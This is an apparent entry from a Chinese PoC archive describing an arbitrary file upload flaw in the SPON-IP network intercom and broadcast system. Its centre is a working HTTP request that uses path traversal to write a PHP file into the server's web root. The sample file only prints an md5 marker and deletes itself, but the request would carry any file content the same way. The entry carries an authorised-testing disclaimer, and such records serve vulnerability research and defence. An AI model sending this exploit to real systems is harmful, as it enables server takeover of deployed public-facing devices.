---
title: 世邦通信SPON-IP网络对讲广播系统 /php/videobacktrackpush.php 文件上传漏洞
cve: ''
severity: 高危
type: 文件上传
vendor: ''
product: 世邦通信SPON-IP
published: '2025-04-01'
poc: Public
language: http
source: https://gobysec.net/updates#SPON-IP
biupoc_url: https://poc.biu.life/ti/ek4uTR42xZzc5jDm8MG49Ub6ofmEF7TqSHFWrqbHeV-XXPAGR5d0eMG3mig5m9j38WnlqR5A3TMG2mgOeOKqiTxMvbqZkBwe6aCEUILAZP7Fqe9h2LJWzBZiFKK8XyQ7rUYgMCxX15x_xVfKDauEe8Xxl02W
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%96%E9%82%A6%E9%80%9A%E4%BF%A1/%E4%B8%96%E9%82%A6%E9%80%9A%E4%BF%A1SPON-IP%E7%BD%91%E7%BB%9C%E5%AF%B9%E8%AE%B2%E5%B9%BF%E6%92%AD%E7%B3%BB%E7%BB%9Fvideobacktrackpush.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/jd_cx/article/details/148086931
- https://cn-sec.com/archives/4136751.html
- https://cn-sec.com/archives/3933093.html
- https://www.ddpoc.com/DVB-2024-6199.html
- https://cn-sec.com/archives/3041047.html
---

# 世邦通信SPON-IP网络对讲广播系统 /php/videobacktrackpush.php 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ek4uTR42xZzc5jDm8MG49Ub6ofmEF7TqSHFWrqbHeV-XXPAGR5d0eMG3mig5m9j38WnlqR5A3TMG2mgOeOKqiTxMvbqZkBwe6aCEUILAZP7Fqe9h2LJWzBZiFKK8XyQ7rUYgMCxX15x_xVfKDauEe8Xxl02W) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件上传
- **影响产品**：世邦通信SPON-IP
- **收录日期**：2025-04-01
- **PoC 状态**：Public

## 描述

世邦通信SPON-IP网络对讲广播系统是一款基于IP网络的高效音频传输解决方案，适用于商场、学校和医院等公共场所。世邦通信SPON-IP网络对讲广播系统videobacktrackpush.php存在任意文件上传漏洞，攻击者可以通过构造特殊请求包上传恶意后门文件，从而获取服务器权限。

## PoC

```http
POST /php/videobacktrackpush.php HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip, deflate
Connection: keep-alive
Content-Length: 187
Content-Type: application/x-www-form-urlencoded
User-Agent: Opera/8.54.(X11; Linux i686; fur-IT) Presto/2.9.160 Version/12.00

jsondata[caller]=1&jsondata[callee]=../../../../../../ICPAS/Wnmp/WWW&jsondata[videoname]=IEh1al.php&jsondata[videocontent]=PD9waHAgZWNobyBtZDUoMTAwODY2Nik7dW5saW5rKF9fRklMRV9fKTs/Pg%3d%3d
```

独立文件：[`pocs/2025/2025_世邦通信spon-ip网络对讲广播系统-php-videobacktrackpush-php-文件上传漏洞.http`](../../pocs/2025/2025_世邦通信spon-ip网络对讲广播系统-php-videobacktrackpush-php-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#SPON-IP
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%96%E9%82%A6%E9%80%9A%E4%BF%A1/%E4%B8%96%E9%82%A6%E9%80%9A%E4%BF%A1SPON-IP%E7%BD%91%E7%BB%9C%E5%AF%B9%E8%AE%B2%E5%B9%BF%E6%92%AD%E7%B3%BB%E7%BB%9Fvideobacktrackpush.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/jd_cx/article/details/148086931
- https://cn-sec.com/archives/4136751.html
- https://cn-sec.com/archives/3933093.html
- https://www.ddpoc.com/DVB-2024-6199.html
- https://cn-sec.com/archives/3041047.html
